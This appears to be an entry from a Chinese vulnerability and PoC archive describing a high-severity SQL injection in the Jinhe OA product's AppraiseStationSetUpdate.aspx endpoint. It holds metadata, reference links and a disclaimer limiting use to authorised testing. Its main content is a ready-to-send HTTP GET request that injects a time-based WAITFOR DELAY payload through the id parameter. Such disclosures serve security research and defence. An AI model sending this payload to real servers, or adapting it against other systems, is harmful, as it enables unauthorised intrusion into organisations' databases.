---
title: 金和OA AppraiseStationSetUpdate.aspx SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 金和
product: 金和OA
published: '2025-10-24'
poc: Public
language: http
source: https://vip.vulbox.com/detail/1981558035000201216
biupoc_url: https://poc.biu.life/ti/mrHCXXPn_UOCN-DyAt1uIVb4IrxLRiUTJRKnxB4l6QnkoUghzOVA-FTbIEAipafHfv7tmyYzNLY9W8f1V2WVhmC4gXjZ79jQuZ6dA5xcvw
references:
- https://mrxn.net/jswz/jhsoft-AppraiseStationSetUpdate-sqli.html
- https://ddpoc.com/DVB-2025-10319.html
- https://cn-sec.com/archives/4622477.html
- https://mrxn.net/tag/sql%E6%B3%A8%E5%85%A5/page/5
---

# 金和OA AppraiseStationSetUpdate.aspx SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/mrHCXXPn_UOCN-DyAt1uIVb4IrxLRiUTJRKnxB4l6QnkoUghzOVA-FTbIEAipafHfv7tmyYzNLY9W8f1V2WVhmC4gXjZ79jQuZ6dA5xcvw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：金和OA
- **收录日期**：2025-10-24
- **PoC 状态**：Public

## 描述

金和OA AppraiseStationSetUpdate.aspx SQL注入漏洞

## PoC

```http
GET /c6/Jhsoft.Web.Appraise/AppraiseStationSetUpdate.aspx/?id=1;WAITFOR+DELAY+%270%3A0%3A5%27-- HTTP/1.1
Host: 
Accept: */*
Accept-Encoding: gzip
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36
```

独立文件：[`pocs/2025/2025_金和oa-appraisestationsetupdate-aspx-sql注入漏洞.http`](../../pocs/2025/2025_金和oa-appraisestationsetupdate-aspx-sql注入漏洞.http)


## 参考链接

- 来源：https://vip.vulbox.com/detail/1981558035000201216
- https://mrxn.net/jswz/jhsoft-AppraiseStationSetUpdate-sqli.html
- https://ddpoc.com/DVB-2025-10319.html
- https://cn-sec.com/archives/4622477.html
- https://mrxn.net/tag/sql%E6%B3%A8%E5%85%A5/page/5
